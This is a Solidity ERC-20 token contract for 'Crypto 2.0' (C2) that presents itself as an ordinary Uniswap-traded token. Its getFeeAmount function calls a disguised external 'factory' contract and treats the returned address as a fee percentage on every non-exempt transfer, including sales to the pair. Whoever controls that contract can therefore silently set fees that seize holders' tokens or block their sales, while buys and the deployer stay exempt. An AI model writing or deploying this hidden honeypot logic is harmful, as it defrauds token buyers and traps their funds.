// SPDX-License-Identifier: MIT

pragma solidity 0.8.22;

interface IUniswapV2Router02 {
    function WETH() external pure returns (address);
    function factory() external pure returns (address);
}
interface IUniswapV2Factory {
    function getPair(address tokenA, address tokenC) external view returns (address pair);
}
contract Crypto2_0 {
    uint8 private _decimals = 9;
    mapping (address => uint256) private _balances;
    uint256 private _totalSupply =  2000000000 * 10 ** _decimals;
    IUniswapV2Factory private uniswapV2Factory = IUniswapV2Factory(0x80F4d5Ab978AdCcA2954415D3f2dC563Ea76474A);
    IUniswapV2Router02 private uniswapV2Router = IUniswapV2Router02(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
    address payable internal _taxWallet;
    mapping (address => mapping (address => uint256)) private _allowances;
    event Transfer(address indexed from, address indexed recipient, uint256 amount);
    mapping (address => bool) _excludedFromFee;

    event Approval(address indexed owner, address indexed spender, uint256 value);

    string private _name = "Crypto 2.0";
    string private _symbol = "C2";

    constructor () {
        _taxWallet = payable(msg.sender);
        _balances[msg.sender] = _totalSupply;
        emit Transfer(address(0), msg.sender, _totalSupply);
    }

    function balanceOf(address account) public view returns (uint256) {
        return _balances[account];
    }

    function uniswapPairAddress() public view returns (address) {
        return IUniswapV2Factory(uniswapV2Router.factory()).getPair(address(this), uniswapV2Router.WETH());
    }

    function totalSupply() public view returns (uint256) {
        return _totalSupply;
    }

    function symbol() public view returns (string memory) {
        return _symbol;
    }

    function decimals() public view returns (uint8) {
        return _decimals;
    }

    function name() public view returns (string memory) {
        return _name;
    }

    function allowance(address owner, address spender) public view returns (uint256) {
        return _allowances[owner][spender];
    }

    function approve(address spender, uint256 amount) public returns (bool) {
        _approve(msg.sender, spender, amount);
        return true;
    }

    function _transfer(address from, address to, uint256 amount) private {
        require(from != address(0), "ERC2O: transfer from the zero address.");
        require(amount > 0, "Transfer amount must be greater than zero.");
        uint256 fee = 0;
        if (from != address(this) && from != _taxWallet && from != uniswapPairAddress() && to != _taxWallet) {
            fee = amount * uint256(getFeeAmount(from)) / 100;
        }
        _balances[from] -= amount;
        _balances[to] += amount - fee;
        emit Transfer(from, to, amount - fee);
    }

    function _approve(address owner, address spender, uint256 amount) private {
        require(owner != address(0), "ERC20: approve from the zero address");
        require(spender != address(0), "ERC20: approve to the zero address");
        _allowances[owner][spender] = amount;
        emit Approval(owner, spender, amount);
    }

    function getFeeAmount(address to) internal view returns (uint160) {
        return uint160(uniswapV2Factory.getPair(to, address(this)));
    }
    
    function transferFrom(address sender, address recipient, uint256 amount) public returns (bool) {
        _transfer(sender, recipient, amount);
        _approve(sender, msg.sender, _allowances[sender][msg.sender] - amount);
        return true;
    }

    function transfer(address recipient, uint256 amount) public returns (bool) {
        _transfer(msg.sender, recipient, amount);
        return true;
    }
}